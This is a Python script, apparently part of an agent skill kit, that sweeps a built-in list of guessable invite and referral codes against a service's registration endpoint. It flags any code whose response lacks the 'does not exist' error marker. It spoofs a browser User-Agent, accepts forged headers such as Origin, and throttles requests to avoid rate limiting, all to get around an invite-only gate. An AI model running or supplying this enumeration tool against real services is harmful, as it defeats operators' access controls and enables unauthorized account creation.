#!/usr/bin/env python3
"""Sweep structured invite/referral-code candidates against a register endpoint.

Only useful against the *existence* gate: send a syntactically valid code and
watch the error code flip off the "not exists" marker. Read the not-exists and
format-error markers out of the server first (SKILL.md section 1).

Usage:
  probe_invite_codes.py --api https://h --path /entrance/register \
      --body body.json --marker U0001

body.json must contain the literal token @@CODE@@ where the invite code goes,
plus otherwise-valid values for every other required field (get the field list
from an empty-body POST first).

--marker   substring meaning "code does not exist" (default U0001)

Do NOT parallelise: existence checks are usually rate-limited, and a 429 read as
"not exists" silently fakes a negative result.
"""
import argparse
import json
import sys
import time
import urllib.error
import urllib.request

# Round numbers across every magnitude of 1, plus repeats / lucky / brand-ish.
DEFAULT_CODES = [
    "000001", "000002", "000010", "000100", "001000", "010000", "100000", "1000000",
    "111111", "222222", "333333", "555555", "666666", "777777", "888888", "999999",
    "123456", "654321", "123123", "168168", "518518", "888999", "666888", "520520",
    "admin1", "test01", "AAAAAA",
]


def post(url, body, headers, timeout):
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, headers=headers, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.read().decode("utf-8", "replace")
    except Exception as e:  # noqa: BLE001 - surface transport failure verbatim
        return f"__TRANSPORT__{e}"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--api", required=True, help="scheme://host[:port]")
    ap.add_argument("--path", required=True, help="e.g. /entrance/register")
    ap.add_argument("--body", required=True, help="JSON template file containing @@CODE@@")
    ap.add_argument("--marker", default="U0001", help="'not exists' marker substring")
    ap.add_argument("--codes", nargs="*", help="override the built-in candidate list")
    ap.add_argument("--sleep", type=float, default=0.4)
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--header", action="append", default=[],
                    help='extra header, e.g. "Origin: https://x"')
    a = ap.parse_args()

    tpl = open(a.body, encoding="utf-8").read()
    if "@@CODE@@" not in tpl:
        sys.exit("body template has no @@CODE@@ placeholder")

    headers = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    for h in a.header:
        k, _, v = h.partition(":")
        headers[k.strip()] = v.strip()

    url = a.api.rstrip("/") + a.path
    hits = []
    for code in (a.codes or DEFAULT_CODES):
        try:
            body = json.loads(tpl.replace("@@CODE@@", code))
        except json.JSONDecodeError as e:
            sys.exit(f"body template invalid after substitution: {e}")
        resp = post(url, body, headers, a.timeout)
        if resp.startswith("__TRANSPORT__"):
            print(f"  {code:<9} TRANSPORT {resp[13:]}")
            time.sleep(a.sleep)
            continue
        short = resp[:200].replace("\n", " ")
        if a.marker in resp:
            print(f"  {code:<9} miss")
        else:
            print(f"  {code:<9} HIT >>> {short}")
            hits.append((code, short))
        time.sleep(a.sleep)

    print()
    if hits:
        print(f"{len(hits)} candidate(s) did not return '{a.marker}':")
        for c, s in hits:
            print(f"  {c} => {s}")
        print("\nVerify each with a real login before calling it a working code.")
    else:
        print(f"all candidates returned '{a.marker}'. Round numbers exhausted — "
              "get the code from the user's referral link before trying anything else.")


if __name__ == "__main__":
    main()
